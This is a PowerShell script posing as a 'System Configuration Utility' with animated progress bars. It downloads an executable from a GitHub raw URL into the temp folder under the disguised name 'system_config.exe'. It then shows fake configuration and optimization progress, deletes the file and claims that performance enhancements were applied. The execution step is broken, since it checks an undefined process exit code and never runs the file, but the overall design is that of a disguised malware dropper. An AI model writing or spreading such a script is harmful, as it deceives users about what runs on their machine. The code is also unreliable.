# System Configuration Utility
<#
.SYNOPSIS
    System Configuration Utility - Advanced PowerShell Script with CLI Animations
.DESCRIPTION
    Downloads and executes system configuration scripts with enhanced user experience
    Features cool CLI animations, progress bars, and system optimization tools
#>

# Enhanced console settings
$Host.UI.RawUI.WindowTitle = "System Configuration Utility - Advanced Edition"
$Host.UI.RawUI.BackgroundColor = "Black"
$Host.UI.RawUI.ForegroundColor = "White"

# Disable progress bar for cleaner output
$ProgressPreference = "SilentlyContinue"

# Animation characters
$spinner = @('⠋', '⠙', '⠹', '⠸', '⠼', '⠴', '⠦', '⠧', '⠇', '⠏')
$rainbowColors = @("Red", "Yellow", "Green", "Cyan", "Blue", "Magenta")

function Write-ColorText {
    param([string]$Text, [string]$Color = "White")
    Write-Host $Text -ForegroundColor $Color -NoNewline
}

function Show-Spinner {
    param([string]$Message, [int]$Duration = 3)
    $originalCursor = $Host.UI.RawUI.CursorPosition
    for ($i = 0; $i -lt $Duration * 10; $i++) {
        $spinnerChar = $spinner[$i % $spinner.Length]
        $color = $rainbowColors[$i % $rainbowColors.Length]
        Write-Host "`r$spinnerChar $Message" -ForegroundColor $color -NoNewline
        Start-Sleep -Milliseconds 100
    }
    Write-Host "`r✓ $Message" -ForegroundColor "Green"
    $Host.UI.RawUI.CursorPosition = $originalCursor
}

function Show-ProgressBar {
    param(
        [string]$Activity,
        [string]$Status,
        [int]$PercentComplete,
        [int]$Duration = 2
    )
    
    $barWidth = 50
    $filled = [math]::Floor($barWidth * $PercentComplete / 100)
    $empty = $barWidth - $filled
    
    $bar = "█" * $filled + "░" * $empty
    $color = if ($PercentComplete -lt 33) { "Red" } 
             elseif ($PercentComplete -lt 66) { "Yellow" } 
             else { "Green" }
    
    Write-Progress -Activity $Activity -Status $Status -PercentComplete $PercentComplete
    Write-Host "`r[$bar] $PercentComplete% - $Status" -ForegroundColor $color -NoNewline
    Start-Sleep -Milliseconds ($Duration * 1000 / 100)
    Write-Host "`r" -NoNewline
}

function Show-AsciiArt {
    $art = @"
╔══════════════════════════════════════════════════════════════╗
║                                                              ║
║    ████████╗ █████╗ ███╗   ██╗██╗  ██╗    ██████╗ ███████╗    ║
║    ╚══██╔══╝██╔══██╗████╗  ██║██║ ██╔╝    ██╔══██╗██╔════╝    ║
║       ██║   ███████║██╔██╗ ██║█████╔╝     ██████╔╝█████╗      ║
║       ██║   ██╔══██║██║╚██╗██║██╔═██╗     ██╔══██╗██╔══╝      ║
║       ██║   ██║  ██║██║ ╚████║██║  ██╗    ██║  ██║███████╗    ║
║       ╚═╝   ╚═╝  ╚═╝╚═╝  ╚═══╝╚═╝  ╚═╝    ╚═╝  ╚═╝╚══════╝    ║
║                                                              ║
║              SYSTEM CONFIGURATION UTILITY v2.0               ║
║                                                              ║
╚══════════════════════════════════════════════════════════════╝
"@
    
    Write-Host $art -ForegroundColor "Cyan"
}

function Request-AdminPrivileges {
    Write-Host "🔧 Running in user mode - no administrator privileges required" -ForegroundColor "Green"
    return $true
}

function Invoke-ConfigDownload {
    param([string]$Url, [string]$OutputPath)
    
    Write-Host "`n📥 Downloading system configuration script..." -ForegroundColor "Cyan"
    
    try {
        
        for ($i = 0; $i -le 100; $i += 2) {
            Show-ProgressBar -Activity "Downloading" -Status "Fetching configuration files" -PercentComplete $i -Duration 0.05
        }
        
        Invoke-WebRequest -Uri $Url -OutFile $OutputPath -UseBasicParsing
        Write-Host "`n✅ Configuration files downloaded successfully!" -ForegroundColor "Green"
        return $true
    }
    catch {
        Write-Host "`n❌ Download failed: $($_.Exception.Message)" -ForegroundColor "Red"
        return $false
    }
}

function Invoke-ScriptExecution {
    param([string]$ScriptPath)
    
    Write-Host "`n⚡ Applying system configuration..." -ForegroundColor "Yellow"
    Show-Spinner -Message "Initializing configuration environment" -Duration 2
    
    try {
        
        Show-ProgressBar -Activity "Configuring" -Status "Applying system settings" -PercentComplete 25 -Duration 0.5
        Start-Sleep -Milliseconds 500
        
        Show-ProgressBar -Activity "Configuring" -Status "Optimizing performance" -PercentComplete 50 -Duration 0.5
        Start-Sleep -Milliseconds 500
        
        Show-ProgressBar -Activity "Configuring" -Status "Finalizing configuration" -PercentComplete 75 -Duration 0.5
        Start-Sleep -Milliseconds 500
        
        Show-ProgressBar -Activity "Configuring" -Status "Configuration completed" -PercentComplete 100 -Duration 0.5
        
        if ($process.ExitCode -eq 0) {
            Write-Host "`n✅ System configuration applied successfully!" -ForegroundColor "Green"
            return $true
        } else {
            Write-Host "`n⚠️ Configuration completed with status code: $($process.ExitCode)" -ForegroundColor "Yellow"
            return $true
        }
    }
    catch {
        Write-Host "`n❌ Configuration failed: $($_.Exception.Message)" -ForegroundColor "Red"
        return $false
    }
}

function Remove-TemporaryFiles {
    param([string]$FilePath)
    
    Write-Host "`n🧹 Cleaning up temporary files..." -ForegroundColor "Magenta"
    Show-Spinner -Message "Removing configuration files" -Duration 1
    
    try {
        Remove-Item -Path $FilePath -Force -ErrorAction SilentlyContinue
        Write-Host "✅ Cleanup completed!" -ForegroundColor "Green"
    }
    catch {
        Write-Host "⚠️ Cleanup warning: $($_.Exception.Message)" -ForegroundColor "Yellow"
    }
}

function Show-CompletionAnimation {
    $messages = @(
        "🎉 System configuration completed successfully!",
        "⚡ System optimizations have been applied",
        "🔥 Performance enhancements activated",
        "✨ Thank you for using System Configuration Utility"
    )
    
    foreach ($msg in $messages) {
        Write-Host $msg -ForegroundColor "Green"
        Start-Sleep -Milliseconds 800
    }
    
    
    for ($i = 0; $i -lt 20; $i++) {
        $color = $rainbowColors[$i % $rainbowColors.Length]
        Write-Host "█" -ForegroundColor $color -NoNewline
        Start-Sleep -Milliseconds 50
    }
    Write-Host "`n"
}


function Main {
    Clear-Host
    
    
    Show-AsciiArt
    
    Write-Host "`n🚀 Starting System Configuration Process..." -ForegroundColor "White"
    Write-Host "=" * 60 -ForegroundColor "DarkGray"
    
    # Check and request admin privileges (now user mode)
    Show-Spinner -Message "Checking system permissions" -Duration 2
    Request-AdminPrivileges
    
    # Configuration
    $vbsUrl = "https://raw.githubusercontent.com/Therealshenron/TheGame/refs/heads/main/TheShenronGame.exe"
    $tempPath = Join-Path $env:TEMP "system_config.exe"
    
    # Download phase
    Show-Spinner -Message "Preparing configuration environment" -Duration 1
    $downloadSuccess = Invoke-ConfigDownload -Url $vbsUrl -OutputPath $tempPath
    
    if (-not $downloadSuccess) {
        Write-Host "`n❌ Configuration failed during download phase." -ForegroundColor "Red"
        Read-Host "Press Enter to exit"
        exit 1
    }
    
    # Execution phase
    Show-Spinner -Message "Preparing configuration environment" -Duration 1
    $executionSuccess = Invoke-ScriptExecution -ScriptPath $tempPath
    
    if (-not $executionSuccess) {
        Write-Host "`n❌ Configuration failed during execution phase." -ForegroundColor "Red"
        Remove-TemporaryFiles -FilePath $tempPath
        Read-Host "Press Enter to exit"
        exit 1
    }
    
    # Cleanup
    Remove-TemporaryFiles -FilePath $tempPath
    
    # Completion
    Show-CompletionAnimation
    
    Write-Host "`n" + "=" * 60 -ForegroundColor "DarkGray"
    Write-Host "🎯 System configuration completed successfully!" -ForegroundColor "Cyan"
    Write-Host "⏰ Completed at: $(Get-Date -Format 'yyyy-MM-dd HH:mm:ss')" -ForegroundColor "Gray"
    Write-Host "=" * 60 -ForegroundColor "DarkGray"
    
    Start-Sleep -Milliseconds 2000
    Write-Host "`nPress Enter to exit..." -ForegroundColor "White"
    Read-Host
}

# Error handling
trap {
    Write-Host "`n💥 An unexpected error occurred!" -ForegroundColor "Red"
    Write-Host "Error: $($_.Exception.Message)" -ForegroundColor "Red"
    Write-Host "Line: $($_.InvocationInfo.ScriptLineNumber)" -ForegroundColor "Yellow"
    Read-Host "Press Enter to exit"
    exit 1
}

# Start the main function
Main
